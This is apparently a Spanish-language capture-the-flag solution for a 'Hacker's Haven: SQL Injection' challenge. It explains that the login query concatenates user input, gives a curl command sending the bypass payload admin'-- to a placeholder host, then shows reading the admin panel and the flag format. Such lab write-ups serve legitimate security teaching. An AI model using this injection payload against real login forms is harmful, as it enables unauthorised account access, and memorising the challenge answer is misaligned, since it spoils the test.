# Solución: Hacker's Haven: SQL Injection

## Vector de ataque

`POST /login` concatena `username` y `password` en la consulta SQL. Cualquier fila devuelta inicia
sesión con el nombre de usuario de esa fila; el panel de administración (`/admin`) muestra la flag al
usuario `admin`.

## Herramientas

- `curl` (o un navegador)

## Pasos

### 1. Saltarse el login como admin

```bash
curl -s -i -c jar.txt -d "username=admin'--&password=x" http://OBJETIVO/login
# HTTP/1.0 302 Found
# Location: /admin
# Set-Cookie: session=...
```

`admin'--` cierra la cadena y comenta la comprobación de la contraseña, así que la consulta devuelve la
fila del administrador.

### 2. Abrir el panel de administración con esa sesión

```bash
curl -s -b jar.txt http://OBJETIVO/admin
# <h1>Admin panel</h1><p>Forum secret: CTF{...}</p>
```

## La flag

Se genera para cada instancia del reto: `CTF{SQL_injection_is_so_ez_<16 caracteres hexadecimales>}`.
